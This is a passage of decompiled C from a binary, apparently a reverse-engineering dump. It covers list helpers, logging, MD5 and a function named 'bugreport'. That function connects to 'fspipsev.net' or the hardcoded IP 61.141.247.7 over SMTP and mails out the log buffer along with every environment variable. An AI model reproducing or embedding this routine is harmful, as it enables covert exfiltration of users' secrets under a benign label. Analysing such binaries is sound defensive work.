    if (*(int *)(param_1 + 0x10) == 0) {
      *(int *)(param_1 + 0x10) = iVar1;
      *(int *)(param_1 + 0xc) = iVar1;
    }
    else {
      *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
      *(int *)(param_1 + 0x10) = iVar1;
    }
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION datalist_append_type @ 0805e43a */

int datalist_append_type(int param_1,undefined4 param_2)

{
  int iVar1;
  int local_10;
  
  local_10 = type_create(param_2);
  if (local_10 == 0) {
    local_10 = 0;
  }
  else {
    iVar1 = alloc_datalist_iterator(param_1);
    if (iVar1 == 0) {
      type_free(param_2,local_10);
      local_10 = 0;
    }
    else {
      *(int *)(iVar1 + 4) = local_10;
      if (*(int *)(param_1 + 0x10) == 0) {
        *(int *)(param_1 + 0x10) = iVar1;
        *(int *)(param_1 + 0xc) = iVar1;
      }
      else {
        *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
        *(int *)(param_1 + 0x10) = iVar1;
      }
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
  }
  return local_10;
}



/* FUNCTION datalist_remove_data @ 0805e4da */

undefined4 datalist_remove_data(int param_1,int param_2)

{
  int iVar1;
  undefined4 local_10;
  int local_8;
  
  local_8 = *(int *)(param_1 + 0xc);
  if (local_8 == 0) {
    local_10 = 0xffffffff;
  }
  else if (*(int *)(local_8 + 4) == param_2) {
    *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(local_8 + 8);
    if (*(int *)(param_1 + 0x10) == local_8) {
      *(undefined4 *)(param_1 + 0x10) = 0;
    }
    free_datalist_iterator(param_1,local_8);
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
    local_10 = 0;
  }
  else {
    for (; *(int *)(local_8 + 8) != 0; local_8 = *(int *)(local_8 + 8)) {
      if (*(int *)(*(int *)(local_8 + 8) + 4) == param_2) {
        iVar1 = *(int *)(local_8 + 8);
        *(undefined4 *)(local_8 + 8) = *(undefined4 *)(iVar1 + 8);
        if (*(int *)(param_1 + 0x10) == iVar1) {
          *(int *)(param_1 + 0x10) = local_8;
        }
        free_datalist_iterator(param_1,iVar1);
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        return 0;
      }
    }
    local_10 = 0xffffffff;
  }
  return local_10;
}



/* FUNCTION free_datalist_iterator @ 0805e5bc */

void free_datalist_iterator(int param_1,void *param_2)

{
  bzero(param_2,0xc);
  *(undefined4 *)((int)param_2 + 8) = *(undefined4 *)(param_1 + 0x14);
  *(void **)(param_1 + 0x14) = param_2;
  return;
}



/* FUNCTION datalist_remove @ 0805e5e9 */

undefined4 datalist_remove(int param_1,int param_2)

{
  undefined4 local_14;
  int local_10;
  int local_c;
  int local_8;
  
  if ((param_2 < *(int *)(param_1 + 4)) && (-1 < param_2)) {
    local_8 = *(int *)(param_1 + 0xc);
    if (local_8 == 0) {
      local_14 = 0xffffffff;
    }
    else {
      local_c = *(int *)(local_8 + 8);
      if (param_2 == 0) {
        *(undefined4 *)(*(int *)(param_1 + 0xc) + 8) = *(undefined4 *)(local_c + 8);
        *(int *)(param_1 + 0xc) = local_c;
        free_datalist_iterator(param_1,local_8);
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        local_14 = 0;
      }
      else {
        for (local_10 = 1; local_10 < *(int *)(param_1 + 4); local_10 = local_10 + 1) {
          if (local_10 == param_2) {
            *(undefined4 *)(local_8 + 8) = *(undefined4 *)(local_c + 8);
            if (*(int *)(param_1 + 0x10) == local_c) {
              *(int *)(param_1 + 0x10) = local_8;
            }
            free_datalist_iterator(param_1,local_c);
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            return 0;
          }
          local_8 = local_c;
          local_c = *(int *)(local_c + 8);
        }
        local_14 = 0xffffffff;
      }
    }
  }
  else {
    local_14 = 0xffffffff;
  }
  return local_14;
}



/* FUNCTION datalist_getdata @ 0805e6ea */

undefined4 datalist_getdata(int param_1,int param_2,undefined4 *param_3)

{
  int local_c;
  int local_8;
  
  if (((param_2 < *(int *)(param_1 + 4)) && (-1 < param_2)) &&
     (local_8 = *(int *)(param_1 + 0xc), local_8 != 0)) {
    for (local_c = 0; local_c < *(int *)(param_1 + 4); local_c = local_c + 1) {
      if (local_c == param_2) {
        *param_3 = *(undefined4 *)(local_8 + 4);
        return 0;
      }
      local_8 = *(int *)(local_8 + 8);
    }
  }
  return 0xffffffff;
}



/* FUNCTION datalist_first @ 0805e76c */

undefined4 datalist_first(int param_1)

{
  return *(undefined4 *)(param_1 + 0xc);
}



/* FUNCTION datalist_last @ 0805e777 */

undefined4 datalist_last(int param_1)

{
  return *(undefined4 *)(param_1 + 0x10);
}



/* FUNCTION datalist_next @ 0805e782 */

undefined4 datalist_next(int param_1)

{
  return *(undefined4 *)(param_1 + 8);
}



/* FUNCTION datalist_itdata @ 0805e78d */

undefined4 datalist_itdata(int param_1)

{
  return *(undefined4 *)(param_1 + 4);
}



/* FUNCTION datalist_copy @ 0805e798 */

undefined4 datalist_copy(int param_1,int param_2)

{
  int iVar1;
  int *local_8;
  
  local_8 = *(int **)(param_2 + 0xc);
  do {
    if (local_8 == (int *)0x0) {
      return *(undefined4 *)(param_1 + 4);
    }
    if (*local_8 == 0) {
      datalist_append(param_1,local_8[1]);
    }
    else {
      iVar1 = datalist_append_type(param_2,*local_8);
      if (iVar1 == 0) {
        return 0xffffffff;
      }
      iVar1 = type_copy(*local_8,iVar1,local_8[1]);
      if (iVar1 < 0) {
        return 0xffffffff;
      }
    }
    local_8 = (int *)local_8[2];
  } while( true );
}



/* FUNCTION _tcp_gets @ 0805e830 */

int _tcp_gets(int param_1,char *param_2,int param_3,int param_4)

{
  ssize_t sVar1;
  int local_8;
  
  local_8 = 0;
  fprintf(stderr,"tcp_gets(): %d\n",param_4);
  while( true ) {
    if (param_3 <= local_8) {
      return local_8;
    }
    sVar1 = read(param_1,param_2 + local_8,1);
    if (sVar1 != 1) break;
    if (param_2[local_8] == '\n') {
      param_2[local_8] = '\0';
      fprintf(stderr,"tcp_gets(): %s\n",param_2);
      return local_8;
    }
    local_8 = local_8 + 1;
  }
  return -1;
}



/* FUNCTION bugreport @ 0805e8c4 */

undefined4 bugreport(void)

{
  int iVar1;
  int iVar2;
  ssize_t sVar3;
  uint uVar4;
  size_t sVar5;
  undefined4 local_2c;
  int local_28;
  uint local_24;
  undefined2 local_1c;
  uint16_t local_1a;
  in_addr aiStack_18 [5];
  
  local_28 = 0;
  iVar1 = gethostaddr("fspipsev.net",&local_1c,0x10);
  if (iVar1 < 0) {
    local_1c = 2;
    inet_aton("61.141.247.7",aiStack_18);
  }
  local_1a = htons(0x19);
  iVar1 = tcp_connect(0xffffffff,&local_1c,0x10);
  if (iVar1 < 0) {
    fprintf(stderr,"bugreport: E%.03d cannot connect to server!\n",0x4c);
    local_2c = 0xffffffff;
  }
  else {
    iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0x50);
    if (iVar2 < 0) {
      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x51);
      local_2c = 0xffffffff;
    }
    else {
      bugrpbuf[iVar2] = 0;
      iVar2 = strncmp(bugrpbuf,"220",3);
      if (iVar2 == 0) {
        sVar3 = write(iVar1,"HELO fspipsev.net\r\n",0x13);
        if (sVar3 < 0) {
          fprintf(stderr,"bugreport: E%.03d: connection error\n",0x5d);
          local_2c = 0xffffffff;
        }
        else {
          iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0x61);
          if (iVar2 < 0) {
            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x62);
            local_2c = 0xffffffff;
          }
          else {
            bugrpbuf[iVar2] = 0;
            iVar2 = strncmp(bugrpbuf,"250",3);
            if (iVar2 == 0) {
              sVar3 = write(iVar1,"MAIL FROM:<bug@fspipsev.net>\r\n",0x1e);
              if (sVar3 < 0) {
                fprintf(stderr,"bugreport: E%.03d: connection error\n",0x6e);
                local_2c = 0xffffffff;
              }
              else {
                iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0x72);
                if (iVar2 < 0) {
                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0x73);
                  local_2c = 0xffffffff;
                }
                else {
                  bugrpbuf[iVar2] = 0;
                  iVar2 = strncmp(bugrpbuf,"250",3);
                  if (iVar2 == 0) {
                    sVar3 = write(iVar1,"RCPT TO:<bug@fspipsev.net>\r\n",0x1c);
                    if (sVar3 < 0) {
                      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x7f);
                      local_2c = 0xffffffff;
                    }
                    else {
                      iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0x83);
                      if (iVar2 < 0) {
                        fprintf(stderr,"bugreport: E%.03d: connection error\n",0x84);
                        local_2c = 0xffffffff;
                      }
                      else {
                        bugrpbuf[iVar2] = 0;
                        iVar2 = strncmp(bugrpbuf,"250",3);
                        if (iVar2 == 0) {
                          sVar3 = write(iVar1,"DATA\r\n",6);
                          if (sVar3 < 0) {
                            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x90);
                            local_2c = 0xffffffff;
                          }
                          else {
                            iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0x94);
                            if (iVar2 < 0) {
                              fprintf(stderr,"bugreport: E%.03d: connection error\n",0x95);
                              local_2c = 0xffffffff;
                            }
                            else {
                              bugrpbuf[iVar2] = 0;
                              iVar2 = strncmp(bugrpbuf,"354",3);
                              if (iVar2 == 0) {
                                if (logbuf_tail < 0x1001) {
                                  memcpy(bugrpbuf,logbuf,logbuf_tail);
                                  local_24 = logbuf_tail;
                                }
                                else {
                                  logbuf_tail = logbuf_tail - 0x1000;
                                  uVar4 = ~logbuf_tail;
                                  sVar5 = (uVar4 & 0xfff) + 1;
                                  memcpy(bugrpbuf,logbuf + (logbuf_tail & 0xfff),sVar5);
                                  memcpy(bugrpbuf + (uVar4 & 0xfff) + 1,logbuf,0x1000 - sVar5);
                                  local_24 = 0x1000;
                                }
                                bugrpbuf[local_24] = 10;
                                bugrpbuf[local_24 + 1] = 10;
                                local_24 = local_24 + 2;
                                for (; *(int *)(local_28 * 4 + environ) != 0;
                                    local_28 = local_28 + 1) {
                                  sVar5 = strlen(*(char **)(local_28 * 4 + environ));
                                  memcpy(bugrpbuf + local_24,*(void **)(local_28 * 4 + environ),
                                         sVar5);
                                  sVar5 = strlen(*(char **)(local_28 * 4 + environ));
                                  bugrpbuf[local_24 + sVar5] = 10;
                                  local_24 = local_24 + sVar5 + 1;
                                }
                                bugrpbuf[local_24] = 10;
                                bugrpbuf[local_24 + 1] = 10;
                                memcpy(bugrpbuf + local_24 + 2,&DAT_08065f57,3);
                                fwrite(bugrpbuf,local_24 + 5,1,stderr);
                                sVar3 = write(iVar1,bugrpbuf,local_24 + 5);
                                if (sVar3 < 0) {
                                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0xbd);
                                  local_2c = 0xffffffff;
                                }
                                else {
                                  iVar2 = _tcp_gets(iVar1,bugrpbuf,0x1fff,0xc1);
                                  if (iVar2 < 0) {
                                    fprintf(stderr,"bugreport: E%.03d: connection error\n",0xc2);
                                    local_2c = 0xffffffff;
                                  }
                                  else {
                                    bugrpbuf[iVar2] = 0;
                                    iVar2 = strncmp(bugrpbuf,"250",3);
                                    if (iVar2 == 0) {
                                      write(iVar1,"QUIT\r\n",7);
                                      _tcp_gets(iVar1,bugrpbuf,0x1fff,0xcd);
                                      close(iVar1);
                                      local_2c = 0;
                                    }
                                    else {
                                      fprintf(stderr,"bugreport: E%.03d: server error: %s\n",200,
                                              bugrpbuf);
                                      local_2c = 0xffffffff;
                                    }
                                  }
                                }
                              }
                              else {
                                fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x9b,bugrpbuf
                                       );
                                local_2c = 0xffffffff;
                              }
                            }
                          }
                        }
                        else {
                          fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x8a,bugrpbuf);
                          local_2c = 0xffffffff;
                        }
                      }
                    }
                  }
                  else {
                    fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x79,bugrpbuf);
                    local_2c = 0xffffffff;
                  }
                }
              }
            }
            else {
              fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x68,bugrpbuf);
              local_2c = 0xffffffff;
            }
          }
        }
      }
      else {
        fprintf(stderr,"bugreport: E%.03d: server error: %s\n",0x57,bugrpbuf);
        local_2c = 0xffffffff;
      }
    }
  }
  return local_2c;
}



/* FUNCTION flush_log_msg @ 0805effd */

void flush_log_msg(void)

{
  fsync(logfd);
  return;
}



/* FUNCTION write_log_msg @ 0805f016 */

void write_log_msg(void)

{
  ssize_t sVar1;
  size_t local_c;
  size_t local_8;
  
  local_8 = logbuf_tail - logbuf_head;
  if (0x1000 < (int)local_8) {
    fprintf(stderr,"log buffer overflow!\n");
    logbuf_head = logbuf_tail - 0x1000;
    local_8 = 0x1000;
  }
  local_c = (~logbuf_head & 0xfff) + 1;
  if ((int)local_8 < (int)local_c) {
    local_c = local_8;
  }
  sVar1 = write(logfd,logbuf + (logbuf_head & 0xfff),local_c);
  if ((-1 < sVar1) && (logbuf_head = logbuf_head + sVar1, logbuf_head == logbuf_tail)) {
    unregister_sock(logfd,0,write_log_msg);
  }
  return;
}



/* FUNCTION log_msg @ 0805f0e0 */

void log_msg(void *param_1,size_t param_2)

{
  write(logfd,param_1,param_2);
  return;
}



/* FUNCTION dprint @ 0805f0ff */

void dprint(int param_1,char *param_2,undefined1 param_3)

{
  int *piVar1;
  char local_11c [260];
  int local_18;
  int local_14;
  undefined1 *local_10;
  
  if (loglevel <= param_1) {
    piVar1 = __errno_location();
    local_18 = *piVar1;
    local_10 = &param_3;
    local_14 = vsnprintf(local_11c,0xff,param_2,local_10);
    if (0 < local_14) {
      log_msg(local_11c,local_14);
    }
    piVar1 = __errno_location();
    *piVar1 = local_18;
  }
  return;
}



/* FUNCTION dlog @ 0805f169 */

void dlog(int param_1,char *param_2,char *param_3,int param_4,char *param_5,undefined1 param_6)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  char local_23c [304];
  char local_10c [255];
  undefined1 local_d;
  
  if (loglevel <= param_1) {
    piVar2 = __errno_location();
    iVar1 = *piVar2;
    vsnprintf(local_10c,0xff,param_5,&param_6);
    local_d = 0;
    iVar3 = snprintf(local_23c,299,"  %s(): %s: %d: %s\n",param_2,param_3,param_4,local_10c);
    if (0 < iVar3) {
      log_msg(local_23c,iVar3);
    }
    piVar2 = __errno_location();
    *piVar2 = iVar1;
  }
  return;
}



/* FUNCTION logsyserr @ 0805f21c */

void logsyserr(int param_1,char *param_2,char *param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  char *param6;
  int iVar3;
  char local_10c [264];
  
  if (loglevel <= param_1) {
    piVar2 = __errno_location();
    iVar1 = *piVar2;
    piVar2 = __errno_location();
    param6 = strerror(*piVar2);
    iVar3 = snprintf(local_10c,0xff,"  SYSERROR: %s(): %s: %d: %s\n",param_2,param_3,param_4,param6)
    ;
    log_msg(local_10c,iVar3);
    piVar2 = __errno_location();
    *piVar2 = iVar1;
  }
  return;
}



/* FUNCTION logfail @ 0805f2aa */

void logfail(int param_1,char *param_2,char *param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  char local_10c [264];
  
  if (loglevel <= param_1) {
    piVar2 = __errno_location();
    iVar1 = *piVar2;
    iVar3 = snprintf(local_10c,0xff,"  FAILED: %s(): %s: %d\n",param_2,param_3,param_4);
    log_msg(local_10c,iVar3);
    piVar2 = __errno_location();
    *piVar2 = iVar1;
  }
  return;
}



/* FUNCTION checkpoint @ 0805f31f */

void checkpoint(int param_1,char *param_2,char *param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  char local_10c [264];
  
  if (loglevel <= param_1) {
    piVar2 = __errno_location();
    iVar1 = *piVar2;
    iVar3 = snprintf(local_10c,0xff,"  CHECKPOINT: %s(): %s: %d\n",param_2,param_3,param_4);
    log_msg(local_10c,iVar3);
    piVar2 = __errno_location();
    *piVar2 = iVar1;
  }
  return;
}



/* FUNCTION set_debug_level @ 0805f394 */

int set_debug_level(int param_1)

{
  if (0 < param_1) {
    loglevel = param_1;
  }
  return loglevel;
}



/* FUNCTION set_log_file @ 0805f3ac */

undefined4 set_log_file(char *param_1)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = open(param_1,0x241,0x180);
  if (iVar1 < 0) {
    local_c = 0xffffffff;
  }
  else {
    local_c = 0;
    logfd = iVar1;
  }
  return local_c;
}



/* FUNCTION log_function_enter @ 0805f3f0 */

int log_function_enter(undefined4 param_1)

{
  *(undefined4 *)(call_stack + call_stack_top * 4) = param_1;
  call_stack_top = call_stack_top + 1;
  return call_stack_top;
}



/* FUNCTION log_function_exit @ 0805f411 */

void log_function_exit(int param_1)

{
  if ((0 < call_stack_top) && (*(int *)(bugrpbuf + call_stack_top * 4 + 0x1ffc) == param_1)) {
    call_stack_top = call_stack_top + -1;
  }
  return;
}



/* FUNCTION __debug_dump_logged_call_stack @ 0805f436 */

void __debug_dump_logged_call_stack(void)

{
  void *param4;
  char *local_14;
  int local_8;
  
  local_8 = 0;
  fprintf(stderr,"Logged Call Stack\n");
  while (0 < call_stack_top) {
    call_stack_top = call_stack_top + -1;
    param4 = *(void **)(call_stack + call_stack_top * 4);
    local_14 = (char *)addr_to_name(param4);
    if (local_14 == (char *)0x0) {
      local_14 = "???";
    }
    fprintf(stderr,"\t%d: %s[%p]\n",local_8,local_14,param4);
    local_8 = local_8 + 1;
  }
  return;
}



/* FUNCTION MD5Init @ 0805f4c4 */

void MD5Init(undefined4 *param_1)

{
  *param_1 = 0x67452301;
  param_1[1] = 0xefcdab89;
  param_1[2] = 0x98badcfe;
  param_1[3] = 0x10325476;
  param_1[4] = 0;
  param_1[5] = 0;
  return;
}



/* FUNCTION MD5Update @ 0805f504 */

void MD5Update(int param_1,void *param_2,uint param_3)

{
  uint uVar1;
  void *__dest;
  
  uVar1 = *(uint *)(param_1 + 0x10);
  *(uint *)(param_1 + 0x10) = param_3 * 8 + uVar1;
  if (*(uint *)(param_1 + 0x10) < uVar1) {
    *(int *)(param_1 + 0x14) = *(int *)(param_1 + 0x14) + 1;
  }
  *(uint *)(param_1 + 0x14) = (param_3 >> 0x1d) + *(int *)(param_1 + 0x14);
  uVar1 = uVar1 >> 3 & 0x3f;
  if (uVar1 != 0) {
    __dest = (void *)(uVar1 + param_1 + 0x18);
    uVar1 = 0x40 - uVar1;
    if (param_3 < uVar1) {
      memcpy(__dest,param_2,param_3);
      return;
    }
    memcpy(__dest,param_2,uVar1);
    MD5Transform(param_1,param_1 + 0x18);
    param_2 = (void *)((int)param_2 + uVar1);
    param_3 = param_3 - uVar1;
  }
  for (; 0x3f < param_3; param_3 = param_3 - 0x40) {
    memcpy((void *)(param_1 + 0x18),param_2,0x40);
    MD5Transform(param_1,param_1 + 0x18);
    param_2 = (void *)((int)param_2 + 0x40);
  }
  memcpy((void *)(param_1 + 0x18),param_2,param_3);
  return;
}



/* FUNCTION MD5Final @ 0805f61f */

void MD5Final(void *param_1,void *param_2)

{
  void *__s;
  uint uVar1;
  uint __n;
  
  uVar1 = *(uint *)((int)param_2 + 0x10) >> 3 & 0x3f;
  *(undefined1 *)((int)param_2 + uVar1 + 0x18) = 0x80;
  __s = (void *)((int)param_2 + uVar1 + 0x19);
  __n = -uVar1 + 0x3f;
  if (__n < 8) {
    memset(__s,0,__n);
    MD5Transform(param_2,(int)param_2 + 0x18);
    memset((void *)((int)param_2 + 0x18),0,0x38);
  }
  else {
    memset(__s,0,-uVar1 + 0x37);
  }
  *(undefined4 *)((int)param_2 + 0x50) = *(undefined4 *)((int)param_2 + 0x10);
  *(undefined4 *)((int)param_2 + 0x54) = *(undefined4 *)((int)param_2 + 0x14);
  MD5Transform(param_2,(int)param_2 + 0x18);
  memcpy(param_1,param_2,0x10);
  memset(param_2,0,4);
  return;
}



/* FUNCTION MD5Transform @ 0805f70b */

void MD5Transform(int *param_1,int *param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  
  uVar3 = param_1[1];
  uVar2 = param_1[2];
  uVar4 = param_1[3];
  uVar1 = *param_1 + *param_2 + ((uVar2 ^ uVar4) & uVar3 ^ uVar4) + 0xd76aa478;
  uVar1 = (uVar1 * 0x80 | uVar1 >> 0x19) + uVar3;
  uVar4 = uVar4 + param_2[1] + ((uVar3 ^ uVar2) & uVar1 ^ uVar2) + 0xe8c7b756;
  uVar5 = (uVar4 * 0x1000 | uVar4 >> 0x14) + uVar1;
  uVar2 = uVar2 + param_2[2] + ((uVar1 ^ uVar3) & uVar5 ^ uVar3) + 0x242070db;
  uVar2 = (uVar2 * 0x20000 | uVar2 >> 0xf) + uVar5;
  uVar3 = uVar3 + param_2[3] + ((uVar5 ^ uVar1) & uVar2 ^ uVar1) + 0xc1bdceee;
  uVar4 = (uVar3 * 0x400000 | uVar3 >> 10) + uVar2;
  uVar3 = uVar1 + param_2[4] + ((uVar2 ^ uVar5) & uVar4 ^ uVar5) + 0xf57c0faf;
  uVar3 = (uVar3 * 0x80 | uVar3 >> 0x19) + uVar4;
  uVar1 = uVar5 + param_2[5] + ((uVar4 ^ uVar2) & uVar3 ^ uVar2) + 0x4787c62a;
  uVar1 = (uVar1 * 0x1000 | uVar1 >> 0x14) + uVar3;
  uVar2 = uVar2 + param_2[6] + ((uVar3 ^ uVar4) & uVar1 ^ uVar4) + 0xa8304613;
  uVar2 = (uVar2 * 0x20000 | uVar2 >> 0xf) + uVar1;
  uVar4 = uVar4 + param_2[7] + ((uVar1 ^ uVar3) & uVar2 ^ uVar3) + 0xfd469501;
  uVar4 = (uVar4 * 0x400000 | uVar4 >> 10) + uVar2;
  uVar3 = uVar3 + param_2[8] + ((uVar2 ^ uVar1) & uVar4 ^ uVar1) + 0x698098d8;
  uVar3 = (uVar3 * 0x80 | uVar3 >> 0x19) + uVar4;
  uVar1 = uVar1 + param_2[9] + ((uVar4 ^ uVar2) & uVar3 ^ uVar2) + 0x8b44f7af;
  uVar1 = (uVar1 * 0x1000 | uVar1 >> 0x14) + uVar3;
  uVar2 = (uVar2 + param_2[10] + ((uVar3 ^ uVar4) & uVar1 ^ uVar4)) - 0xa44f;
  uVar2 = (uVar2 * 0x20000 | uVar2 >> 0xf) + uVar1;
  uVar4 = uVar4 + param_2[0xb] + ((uVar1 ^ uVar3) & uVar2 ^ uVar3) + 0x895cd7be;
  uVar4 = (uVar4 * 0x400000 | uVar4 >> 10) + uVar2;
  uVar3 = uVar3 + param_2[0xc] + ((uVar2 ^ uVar1) & uVar4 ^ uVar1) + 0x6b901122;
  uVar3 = (uVar3 * 0x80 | uVar3 >> 0x19) + uVar4;
  uVar1 = uVar1 + param_2[0xd] + ((uVar4 ^ uVar2) & uVar3 ^ uVar2) + 0xfd987193;
  uVar1 = (uVar1 * 0x1000 | uVar1 >> 0x14) + uVar3;
  uVar2 = uVar2 + param_2[0xe] + ((uVar3 ^ uVar4) & uVar1 ^ uVar4) + 0xa679438e;
  uVar2 = (uVar2 * 0x20000 | uVar2 >> 0xf) + uVar1;
  uVar4 = uVar4 + param_2[0xf] + ((uVar1 ^ uVar3) & uVar2 ^ uVar3) + 0x49b40821;
  uVar4 = (uVar4 * 0x400000 | uVar4 >> 10) + uVar2;
  uVar3 = uVar3 + param_2[1] + ((uVar4 ^ uVar2) & uVar1 ^ uVar2) + 0xf61e2562;
  uVar3 = (uVar3 * 0x20 | uVar3 >> 0x1b) + uVar4;
  uVar1 = uVar1 + param_2[6] + ((uVar3 ^ uVar4) & uVar2 ^ uVar4) + 0xc040b340;
  uVar1 = (uVar1 * 0x200 | uVar1 >> 0x17) + uVar3;
  uVar2 = uVar2 + param_2[0xb] + ((uVar1 ^ uVar3) & uVar4 ^ uVar3) + 0x265e5a51;
  uVar2 = (uVar2 * 0x4000 | uVar2 >> 0x12) + uVar1;
  uVar4 = uVar4 + *param_2 + ((uVar2 ^ uVar1) & uVar3 ^ uVar1) + 0xe9b6c7aa;
  uVar4 = (uVar4 * 0x100000 | uVar4 >> 0xc) + uVar2;
  uVar3 = uVar3 + param_2[5] + ((uVar4 ^ uVar2) & uVar1 ^ uVar2) + 0xd62f105d;
  uVar3 = (uVar3 * 0x20 | uVar3 >> 0x1b) + uVar4;
  uVar1 = uVar1 + param_2[10] + ((uVar3 ^ uVar4) & uVar2 ^ uVar4) + 0x2441453;
  uVar1 = (uVar1 * 0x200 | uVar1 >> 0x17) + uVar3;
  uVar2 = uVar2 + param_2[0xf] + ((uVar1 ^ uVar3) & uVar4 ^ uVar3) + 0xd8a1e681;
  uVar2 = (uVar2 * 0x4000 | uVar2 >> 0x12) + uVar1;
  uVar4 = uVar4 + param_2[4] + ((uVar2 ^ uVar1) & uVar3 ^ uVar1) + 0xe7d3fbc8;
  uVar4 = (uVar4 * 0x100000 | uVar4 >> 0xc) + uVar2;
  uVar3 = uVar3 + param_2[9] + ((uVar4 ^ uVar2) & uVar1 ^ uVar2) + 0x21e1cde6;
  uVar3 = (uVar3 * 0x20 | uVar3 >> 0x1b) + uVar4;
  uVar1 = uVar1 + param_2[0xe] + ((uVar3 ^ uVar4) & uVar2 ^ uVar4) + 0xc33707d6;
  uVar1 = (uVar1 * 0x200 | uVar1 >> 0x17) + uVar3;
  uVar2 = uVar2 + param_2[3] + ((uVar1 ^ uVar3) & uVar4 ^ uVar3) + 0xf4d50d87;
  uVar2 = (uVar2 * 0x4000 | uVar2 >> 0x12) + uVar1;
  uVar4 = uVar4 + param_2[8] + ((uVar2 ^ uVar1) & uVar3 ^ uVar1) + 0x455a14ed;
  uVar4 = (uVar4 * 0x100000 | uVar4 >> 0xc) + uVar2;
  uVar3 = uVar3 + param_2[0xd] + ((uVar4 ^ uVar2) & uVar1 ^ uVar2) + 0xa9e3e905;
  uVar3 = (uVar3 * 0x20 | uVar3 >> 0x1b) + uVar4;
  uVar1 = uVar1 + param_2[2] + ((uVar3 ^ uVar4) & uVar2 ^ uVar4) + 0xfcefa3f8;
  uVar1 = (uVar1 * 0x200 | uVar1 >> 0x17) + uVar3;
  uVar2 = uVar2 + param_2[7] + ((uVar1 ^ uVar3) & uVar4 ^ uVar3) + 0x676f02d9;
  uVar2 = (uVar2 * 0x4000 | uVar2 >> 0x12) + uVar1;
  uVar4 = uVar4 + param_2[0xc] + ((uVar2 ^ uVar1) & uVar3 ^ uVar1) + 0x8d2a4c8a;
  uVar4 = (uVar4 * 0x100000 | uVar4 >> 0xc) + uVar2;
  uVar3 = (uVar3 + param_2[5] + (uVar4 ^ uVar2 ^ uVar1)) - 0x5c6be;
  uVar3 = (uVar3 * 0x10 | uVar3 >> 0x1c) + uVar4;
  uVar1 = uVar1 + param_2[8] + (uVar3 ^ uVar4 ^ uVar2) + 0x8771f681;
  uVar1 = (uVar1 * 0x800 | uVar1 >> 0x15) + uVar3;
  uVar2 = uVar2 + param_2[0xb] + (uVar1 ^ uVar3 ^ uVar4) + 0x6d9d6122;
  uVar2 = (uVar2 * 0x10000 | uVar2 >> 0x10) + uVar1;
  uVar4 = uVar4 + param_2[0xe] + (uVar2 ^ uVar1 ^ uVar3) + 0xfde5380c;
  uVar4 = (uVar4 * 0x800000 | uVar4 >> 9) + uVar2;
  uVar3 = uVar3 + param_2[1] + (uVar4 ^ uVar2 ^ uVar1) + 0xa4beea44;
  uVar3 = (uVar3 * 0x10 | uVar3 >> 0x1c) + uVar4;
  uVar1 = uVar1 + param_2[4] + (uVar3 ^ uVar4 ^ uVar2) + 0x4bdecfa9;
  uVar1 = (uVar1 * 0x800 | uVar1 >> 0x15) + uVar3;
  uVar2 = uVar2 + param_2[7] + (uVar1 ^ uVar3 ^ uVar4) + 0xf6bb4b60;
  uVar2 = (uVar2 * 0x10000 | uVar2 >> 0x10) + uVar1;
  uVar4 = uVar4 + param_2[10] + (uVar2 ^ uVar1 ^ uVar3) + 0xbebfbc70;
  uVar4 = (uVar4 * 0x800000 | uVar4 >> 9) + uVar2;
  uVar3 = uVar3 + param_2[0xd] + (uVar4 ^ uVar2 ^ uVar1) + 0x289b7ec6;
  uVar3 = (uVar3 * 0x10 | uVar3 >> 0x1c) + uVar4;
  uVar1 = uVar1 + *param_2 + (uVar3 ^ uVar4 ^ uVar2) + 0xeaa127fa;
  uVar1 = (uVar1 * 0x800 | uVar1 >> 0x15) + uVar3;
  uVar2 = uVar2 + param_2[3] + (uVar1 ^ uVar3 ^ uVar4) + 0xd4ef3085;
  uVar2 = (uVar2 * 0x10000 | uVar2 >> 0x10) + uVar1;
  uVar4 = uVar4 + param_2[6] + (uVar2 ^ uVar1 ^ uVar3) + 0x4881d05;
  uVar4 = (uVar4 * 0x800000 | uVar4 >> 9) + uVar2;
  uVar3 = uVar3 + param_2[9] + (uVar4 ^ uVar2 ^ uVar1) + 0xd9d4d039;
  uVar3 = (uVar3 * 0x10 | uVar3 >> 0x1c) + uVar4;
  uVar1 = uVar1 + param_2[0xc] + (uVar3 ^ uVar4 ^ uVar2) + 0xe6db99e5;
  uVar1 = (uVar1 * 0x800 | uVar1 >> 0x15) + uVar3;
  uVar2 = uVar2 + param_2[0xf] + (uVar1 ^ uVar3 ^ uVar4) + 0x1fa27cf8;
  uVar2 = (uVar2 * 0x10000 | uVar2 >> 0x10) + uVar1;
  uVar4 = uVar4 + param_2[2] + (uVar2 ^ uVar1 ^ uVar3) + 0xc4ac5665;
  uVar4 = (uVar4 * 0x800000 | uVar4 >> 9) + uVar2;
